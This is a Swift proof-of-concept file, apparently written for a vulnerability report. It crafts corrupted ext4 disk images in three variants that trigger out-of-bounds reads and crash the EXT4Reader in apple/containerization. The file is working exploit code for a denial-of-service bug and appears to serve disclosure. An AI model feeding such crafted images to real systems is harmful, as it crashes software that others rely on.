//===----------------------------------------------------------------------===//
// Standalone executable PoC — runs WITHOUT macOS (Linux / GitHub Codespaces OK).
//
// Install into a clone of apple/containerization as:
//     Sources/ext4poc/main.swift
// and add the executable target (see Package_ext4poc_snippet.txt). Then:
//     swift run ext4poc A      # dir-entry record_length  -> getDirEntries OOB
//     swift run ext4poc B      # dir-entry name_length    -> getDirEntries OOB
//     swift run ext4poc C      # extent-header entries    -> getExtents OOB
//
// Uses ONLY public ContainerizationEXT4 API (no @testable), so it links against the
// library product and does not pull in the macOS-only targets. Each variant is
// EXPECTED TO ABORT the process with "Fatal error: ... out of bounds" while
// constructing EXT4.EXT4Reader (the reader builds its tree in init()).
//===----------------------------------------------------------------------===//

import ContainerizationEXT4
import Foundation
import SystemPackage

let blockSize = 4096
let markerName = "ZZPWNEDMARKERZZ"  // unique, 15 bytes
let S_IFREG_0644: UInt16 = 0x81A4    // S_IFREG (0x8000) | 0o644

func buildValidImage() throws -> URL {
    let url = FileManager.default.temporaryDirectory
        .appendingPathComponent("ext4-oob-poc-\(UUID().uuidString).img")
    let fmt = try EXT4.Formatter(FilePath(url.path), minDiskSize: 4 * 1024 * 1024)
    let data = Data("x\n".utf8)
    let stream = InputStream(data: data)
    stream.open()
    defer { stream.close() }
    try fmt.create(path: FilePath("/\(markerName)"), mode: S_IFREG_0644, buf: stream)
    try fmt.close()
    return url
}

func writeU16LE(_ data: inout Data, _ off: Int, _ v: Int) {
    data[off] = UInt8(v & 0xFF); data[off + 1] = UInt8((v >> 8) & 0xFF)
}
func writeU32LE(_ data: inout Data, _ off: Int, _ v: Int) {
    data[off] = UInt8(v & 0xFF); data[off + 1] = UInt8((v >> 8) & 0xFF)
    data[off + 2] = UInt8((v >> 16) & 0xFF); data[off + 3] = UInt8((v >> 24) & 0xFF)
}
func readU16LE(_ data: Data, _ off: Int) -> Int { Int(data[off]) | (Int(data[off + 1]) << 8) }

func locateMarkerEntry(_ image: Data) -> (entryStart: Int, blockStart: Int)? {
    guard let r = image.range(of: Data(markerName.utf8)) else { return nil }
    let entryStart = r.lowerBound - 8
    guard entryStart >= 0 else { return nil }
    return (entryStart, (entryStart / blockSize) * blockSize)
}

func openReader(_ url: URL) {
    _ = try! EXT4.EXT4Reader(blockDevice: FilePath(url.path))
}

let variant = CommandLine.arguments.count > 1 ? CommandLine.arguments[1].uppercased() : "A"
print(">>> ext4poc variant \(variant): building valid image…")
let url = try buildValidImage()
defer { try? FileManager.default.removeItem(at: url) }

// Sanity: a pristine image opens cleanly.
openReader(url)
print(">>> pristine image parsed OK; now corrupting and re-opening (expect abort)…")

var image = try Data(contentsOf: url)

switch variant {
case "A":
    guard let (entryStart, blockStart) = locateMarkerEntry(image) else { fatalError("marker not found") }
    let off = entryStart - blockStart
    writeU16LE(&image, entryStart + 4, (blockSize - 3) - off)   // offset lands at blockEnd-3
    try image.write(to: url)
case "B":
    guard let (entryStart, blockStart) = locateMarkerEntry(image) else { fatalError("marker not found") }
    let off = entryStart - blockStart
    let crafted = blockSize - 8                                 // 4088
    writeU16LE(&image, entryStart + 4, crafted - off)           // jump offset to 4088
    let c = blockStart + crafted
    writeU32LE(&image, c + 0, 2)                                // inode nonzero
    writeU16LE(&image, c + 4, 8)                                // rec_len >= 8 so (A) passes
    image[c + 6] = 200                                          // name_len -> 4096+200 OOB at (B)
    image[c + 7] = 1
    try image.write(to: url)
case "C":
    let magicLE = Data([0x0A, 0xF3])                            // ExtentHeaderMagic 0xf30a, LE
    var from = image.startIndex
    var done = false
    while let r = image.range(of: magicLE, in: from..<image.endIndex) {
        let m = r.lowerBound
        if m + 12 <= image.count {
            let entries = readU16LE(image, m + 2), depth = readU16LE(image, m + 6)
            if depth <= 1 && entries >= 1 && entries <= 4 {
                writeU16LE(&image, m + 2, 0x00FF)               // entries = 255
                done = true; break
            }
        }
        from = image.index(after: r.lowerBound)
    }
    guard done else { fatalError("no plausible extent header found") }
    try image.write(to: url)
default:
    fatalError("unknown variant \(variant); use A, B, or C")
}

openReader(url)   // <-- EXPECTED TO ABORT HERE (out-of-bounds subdata in the reader)
print("!!! NO CRASH: EXT4Reader init succeeded on corrupted image — bug may be fixed; re-audit before reporting.")
